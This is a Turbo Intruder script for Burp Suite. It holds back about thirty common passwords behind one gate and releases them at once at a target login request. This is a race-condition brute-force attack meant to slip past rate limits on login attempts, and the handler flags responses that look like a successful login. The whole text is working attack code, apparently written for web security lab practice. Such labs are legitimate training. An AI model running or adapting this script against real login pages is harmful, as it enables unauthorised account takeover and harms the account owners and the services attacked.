def queueRequests(target, wordlists):
    # 1. SETUP ENGINE
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)

    # 2. PASSWORD LIST
    passwords = [
        "123123", "abc123", "football", "monkey", "letmein", "shadow", 
        "master", "666666", "qwertyuiop", "123321", "mustang", "123456", 
        "password", "12345678", "qwerty", "123456789", "12345", "1234", 
        "111111", "1234567", "dragon", "1234567890", "michael", "x654321", 
        "superman", "1qaz2wsx", "baseball", "7777777", "121212", "000000"
    ]

    # 3. QUEUE & GATE
    for password in passwords:
        # FIX: Removed 'payload=', passed password as second argument directly
        engine.queue(target.req, password, gate='race_gate')

    # 4. FIRE
    engine.openGate('race_gate')

def handleResponse(req, interesting):
    # Filter for success (302) or anything not a standard error
    if req.status != 400 and req.status != 403:
        table.add(req)
